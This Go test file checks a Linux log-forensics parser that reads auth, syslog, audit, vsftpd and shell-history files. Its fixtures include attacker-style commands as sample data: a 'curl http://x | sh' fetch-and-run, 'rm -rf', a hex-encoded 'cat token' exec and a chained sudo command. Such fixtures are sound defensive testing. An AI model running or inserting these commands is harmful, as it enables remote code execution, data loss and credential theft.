package linuxlogs

import (
	"context"
	"os"
	"path/filepath"
	"testing"
	"time"
)

func write(t *testing.T, root, rel, content string) string {
	t.Helper()
	p := filepath.Join(root, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	return p
}

func TestKindOf(t *testing.T) {
	for rel, want := range map[string]string{
		"uploads/auto/var/log/auth.log":           KindAuth,
		"uploads/auto/var/log/auth.log.2.gz":      KindAuth,
		"root/var/log/secure-20261101":            KindAuth,
		"root/var/log/messages-20261101.gz":       KindSyslog,
		"var/log/syslog.1":                        KindSyslog,
		"var/log/cron":                            KindCron,
		"var/log/audit/audit.log.3":               KindAudit,
		"var/log/vsftpd.log":                      KindVsftpd,
		"home/alice/.bash_history":                KindHistory,
		"root/.zsh_history":                       KindHistory,
		"var/log/httpd/error_log":                 "",
		"var/log/nginx/access.log":                "",
		"etc/secure":                              "", // not under a log directory
		"var/log/auth.log.bak":                    "",
		"uploads/auto/var/log/journal/x/system@1": "",
	} {
		if got := kindOf(rel); got != want {
			t.Errorf("%s: got %q want %q", rel, got, want)
		}
	}
}

func TestDiscoverDedupesAndDecodes(t *testing.T) {
	root := t.TempDir()
	write(t, root, "uploads/auto/var/log/secure", "x\n")
	write(t, root, "uploads/auto/var%2Flog/secure.copy", "x\n") // not a log name
	write(t, root, "uploads/auto/%2Fvar%2Flog%2Fmessages", "y\n")
	write(t, root, "uploads/other/var/log/secure", "x\n") // identical copy
	files, dups, err := Discover(root)
	if err != nil {
		t.Fatal(err)
	}
	if len(files) != 2 || len(dups) != 1 {
		t.Fatalf("files=%+v dups=%+v", files, dups)
	}
}

func TestParseSyslogBSDYearAndZone(t *testing.T) {
	paris, _ := time.LoadLocation("Europe/Paris")
	ref := time.Date(2026, 1, 3, 10, 0, 0, 0, time.UTC)
	ev := ParseSyslog("Dec 31 23:30:00 web1 sshd[4242]: Failed password for invalid user admin from 203.0.113.9 port 51022 ssh2", paris, "zone", ref)
	if ev == nil {
		t.Fatal("not parsed")
	}
	// 31 Dec 2025 23:30 Paris (+01:00) = 22:30 UTC, previous year.
	if want := time.Date(2025, 12, 31, 22, 30, 0, 0, time.UTC); !ev.TS.Equal(want) {
		t.Fatalf("ts %v want %v", ev.TS, want)
	}
	f := ev.Fields
	if ev.Program != "sshd" || f["host"] != "web1" || f["pid"] != "4242" || f["user"] != "admin" ||
		f["source_ip"] != "203.0.113.9" || f["source_port"] != "51022" || f["outcome"] != "failure" || f["auth_method"] != "password" {
		t.Fatalf("fields %+v", f)
	}
}

func TestParseSyslogISOAndSSHVariants(t *testing.T) {
	ev := ParseSyslog("2026-11-20T08:15:02.123456+01:00 db1 sshd-session[99]: Accepted publickey for root from 10.0.0.5 port 40000 ssh2: ED25519 SHA256:abc", time.UTC, "", time.Now())
	if ev == nil || ev.Program != "sshd" || ev.Fields["outcome"] != "success" || ev.Fields["user"] != "root" || ev.Fields["auth_method"] != "publickey" {
		t.Fatalf("%+v", ev)
	}
	if want := time.Date(2026, 11, 20, 7, 15, 2, 123456000, time.UTC); !ev.TS.Equal(want) {
		t.Fatalf("ts %v", ev.TS)
	}
	ev = ParseSyslog("Nov 20 08:15:02 db1 sshd[1]: Invalid user oracle from 198.51.100.7 port 2222", time.UTC, "", time.Now())
	if ev.Fields["user"] != "oracle" || ev.Fields["source_ip"] != "198.51.100.7" || ev.Fields["reason"] != "invalid_user" {
		t.Fatalf("%+v", ev.Fields)
	}
	ev = ParseSyslog("Nov 20 08:15:02 db1 sshd[1]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=198.51.100.8  user=root", time.UTC, "", time.Now())
	if ev.Fields["source_ip"] != "198.51.100.8" || ev.Fields["user"] != "root" || ev.Fields["outcome"] != "failure" {
		t.Fatalf("%+v", ev.Fields)
	}
	if ParseSyslog("garbage line", time.UTC, "", time.Now()) != nil {
		t.Fatal("garbage parsed")
	}
}

func TestParseSudo(t *testing.T) {
	ev := ParseSyslog("Nov 20 08:15:02 db1 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=#-1 ; COMMAND=/usr/bin/id ; echo a=b", time.UTC, "", time.Now())
	f := ev.Fields
	if ev.Program != "sudo" || f["sudo_user"] != "alice" || f["user"] != "#-1" || f["tty"] != "pts/0" ||
		f["pwd"] != "/home/alice" || f["command"] != "/usr/bin/id ; echo a=b" {
		t.Fatalf("%+v", f)
	}
}

func TestParseAuditExecveHexAndEnriched(t *testing.T) {
	ev := ParseAudit(`type=EXECVE msg=audit(1763626502.123:4711): argc=3 a0="bash" a1="-c" a2=69642026262063617420746F6B656E`)
	if ev == nil {
		t.Fatal("not parsed")
	}
	f := ev.Fields
	if f["type"] != "EXECVE" || f["a2"] != "id && cat token" || f["cmdline"] != "bash -c id && cat token" {
		t.Fatalf("%+v", f)
	}
	if ev.TS.UnixMilli() != 1763626502123 || ev.Decoded != "id && cat token" {
		t.Fatalf("ts=%v decoded=%q", ev.TS, ev.Decoded)
	}

	ev = ParseAudit("type=SYSCALL msg=audit(1763626502.200:4712): arch=c000003e syscall=319 success=yes exit=3 a0=7ffd a1=0 items=0 ppid=1 pid=2 auid=1000 uid=0 euid=0 comm=\"x\" exe=\"/tmp/x\" key=(null)\x1dARCH=x86_64 SYSCALL=memfd_create AUID=\"alice\" UID=\"root\"")
	f = ev.Fields
	if f["syscall"] != "memfd_create" || f["syscall_nr"] != "319" || f["a0"] != "7ffd" || f["auid"] != "1000" || f["auid_name"] != "alice" || f["exe"] != "/tmp/x" {
		t.Fatalf("%+v", f)
	}

	// RAW format: the number is translated.
	ev = ParseAudit(`type=SYSCALL msg=audit(1763626502.300:4713): arch=c00000b7 syscall=92 success=yes a0=40000 comm="setarch" exe="/usr/bin/setarch"`)
	if ev.Fields["syscall"] != "personality" || ev.Fields["a0"] != "40000" {
		t.Fatalf("%+v", ev.Fields)
	}
}

func TestParseAuditNestedMsg(t *testing.T) {
	ev := ParseAudit(`type=USER_LOGIN msg=audit(1763626502.000:10): pid=1 uid=0 auid=1000 ses=3 msg='op=login acct="alice" exe="/usr/sbin/sshd" hostname=? addr=203.0.113.9 terminal=ssh res=failed'`)
	f := ev.Fields
	if f["op"] != "login" || f["acct"] != "alice" || f["addr"] != "203.0.113.9" || f["res"] != "failed" || f["pid"] != "1" {
		t.Fatalf("%+v", f)
	}
}

func TestParseHistoryAndVsftpd(t *testing.T) {
	root := t.TempDir()
	p := write(t, root, "root/.bash_history", "ls\n#1763626502\ncurl http://x | sh\n")
	var got []Event
	_, _, err := Parse(context.Background(), LogFile{Path: p, Rel: "root/.bash_history", Kind: KindHistory}, time.UTC, "", func(e Event) error {
		got = append(got, e)
		return nil
	})
	if err != nil || len(got) != 2 {
		t.Fatalf("err=%v %+v", err, got)
	}
	if got[0].HasTS || !got[1].HasTS || got[1].TS.Unix() != 1763626502 || got[1].Fields["command"] != "curl http://x | sh" || got[1].Line != 3 {
		t.Fatalf("%+v", got)
	}
	var h historyState
	if ev := h.parse(": 1763626502:0;rm -rf /tmp/x"); ev == nil || !ev.HasTS || ev.Fields["command"] != "rm -rf /tmp/x" {
		t.Fatalf("zsh %+v", ev)
	}

	ev := parseVsftpd("Thu Nov 20 08:15:02 2026 [pid 3] [ftp] FAIL LOGIN: Client \"::ffff:10.0.0.1\"", time.UTC, "")
	if ev == nil || ev.TS.Day() != 20 || ev.Fields["message"] == "" {
		t.Fatalf("%+v", ev)
	}
}

func TestLocation(t *testing.T) {
	root := t.TempDir()
	if loc, _ := Location(root); loc != time.UTC {
		t.Fatal("default must be UTC")
	}
	write(t, root, "uploads/auto/etc/timezone", "Europe/Paris\n")
	if loc, _ := Location(root); loc.String() != "Europe/Paris" {
		t.Fatalf("timezone: %v", loc)
	}
	root = t.TempDir()
	write(t, root, "etc/sysconfig/clock", "ZONE=\"America/New_York\"\nUTC=true\n")
	if loc, _ := Location(root); loc.String() != "America/New_York" {
		t.Fatalf("clock: %v", loc)
	}
}

func TestPlatformRulesParse(t *testing.T) {
	if len(PlatformRules()) == 0 || PlatformRulesVersion() == "" {
		t.Fatal("no platform rules")
	}
}
